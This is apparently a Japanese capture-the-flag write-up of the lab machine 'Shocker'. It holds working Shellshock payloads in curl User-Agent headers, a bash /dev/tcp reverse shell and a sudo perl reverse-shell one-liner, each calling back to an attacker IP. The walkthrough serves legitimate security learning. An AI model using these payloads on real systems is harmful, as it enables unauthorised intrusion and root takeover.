# Shocker

| | |
|---|---|
| OS | Linux (Ubuntu) |
| Difficulty | Easy |
| 攻略日 | 2022-01-25 |
| 主要テクニック | Shellshock (CVE-2014-6271) による CGI 経由RCE / sudo perl による権限昇格 |

## Summary

`/cgi-bin/` 配下にシェルスクリプト `user.sh` が存在し、Apache の CGI が Bash の Shellshock (CVE-2014-6271) に脆弱。User-Agent ヘッダに悪意あるペイロードを仕込んでRCEを達成し、リバースシェルを取得する。`shelly` ユーザーは `sudo` で `/usr/bin/perl` をパスワードなし実行できるため、perl のワンライナーで root シェルを取得する。

## Recon

### nmap

```
$ sudo nmap -sV -sT 10.10.10.56
PORT     STATE SERVICE VERSION
80/tcp   open  http    Apache httpd 2.4.18 ((Ubuntu))
2222/tcp open  ssh     OpenSSH 7.2p2 Ubuntu
```

HTTP(80) と、非標準ポートの SSH(2222)。

![](../img/Shocker_01.png)

### Web / ディレクトリ探索

`http://10.10.10.56/` は "Don't Bug Me!" の画像だけで手がかりなし。`/cgi-bin/` は 403 だが存在する。CGIディレクトリがある時点で Shellshock を疑う。

![](../img/Shocker_04.png)
![](../img/Shocker_05.png)

`cgi-bin` 配下を拡張子 `.sh` 等でgobuster探索し、`user.sh` を発見。

```
$ gobuster dir -u http://10.10.10.56/cgi-bin/ -w raft-medium-directories.txt -x sh,cgi
/user.sh  (Status: 200) [Size: 118]
```

![](../img/Shocker_06.png)

> 補足: `/cgi-bin/` 配下の実行可能スクリプト（`.sh` / `.cgi`）は、リクエスト処理時に Bash を起動する。この Bash が脆弱バージョンだと Shellshock が刺さる。CGIディレクトリの発見は Shellshock 探索の起点。

## Foothold

### Shellshock (CVE-2014-6271)

HTTPヘッダ（User-Agent）経由で関数定義の後ろにコマンドを注入する。まず疎通確認。

```
$ curl -H "User-Agent: () { :;}; echo; echo test" http://10.10.10.56/cgi-bin/user.sh
test
Content-Type: text/plain
...
```

`test` が返り、コマンドが実行されていることを確認。

![](../img/Shocker_07.png)

> 補足: Shellshock は Bash が環境変数に入った「関数定義 `() { :;}`」の直後の文字列まで実行してしまうバグ。CGIはHTTPヘッダを環境変数に展開してスクリプトへ渡すため、User-Agent等に `() { :;}; <コマンド>` を入れるとそのコマンドがサーバ上で実行される。

### リバースシェル

同じ手法でリバースシェルのコマンドを注入し、nc で受ける。

```
$ curl -H "User-Agent: () { :;}; echo; /bin/bash -i >& /dev/tcp/10.10.16.2/444 0>&1" \
  http://10.10.10.56/cgi-bin/user.sh
```

```
$ nc -nlvp 444
shelly@Shocker:/usr/lib/cgi-bin$ id
uid=1000(shelly) ... groups=...(sambashare)
```

![](../img/Shocker_09.png)

## Privilege Escalation

### sudo 権限の確認

```
$ sudo -l
User shelly may run the following commands on Shocker:
    (root) NOPASSWD: /usr/bin/perl
```

`perl` をパスワードなしで root 実行できる。

![](../img/Shocker_10.png)

### sudo perl で root

perl から直接 root シェルを起動する（[GTFOBins](https://gtfobins.github.io/gtfobins/perl/) の sudo パターン）。ここではリバースシェルを飛ばす形で取得。

```
$ sudo perl -e 'use Socket;$p=123;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));
  connect(S,sockaddr_in($p,inet_aton("10.10.16.2")));open(STDIN,">&S");
  open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");'
```

```
$ nc -nlvp 123
# id
uid=0(root) gid=0(root) groups=0(root)
```

![](../img/Shocker_13.png)

> 補足: `sudo -l` で root 実行できるバイナリが見つかったら、まず GTFOBins を引く。perl / python / vim / find など多くのバイナリは、sudo 実行権限さえあればシェルエスケープで即 root になれる。NOPASSWD 指定だとパスワードすら不要。

user flag: `<REDACTED>`
root flag: `<REDACTED>`

## Lessons Learned

- `/cgi-bin/` の存在は Shellshock を真っ先に疑う合図。CGIスクリプトを1つ見つければ User-Agent 注入で疎通確認できる。
- Shellshock はHTTPヘッダ経由で刺さるため、User-Agent 以外（Referer, Cookie 等）でも成立しうる。
- Linux権限昇格の初手は `sudo -l`。root実行可能バイナリは GTFOBins でエスケープ手段を確認する。NOPASSWD は特に危険。
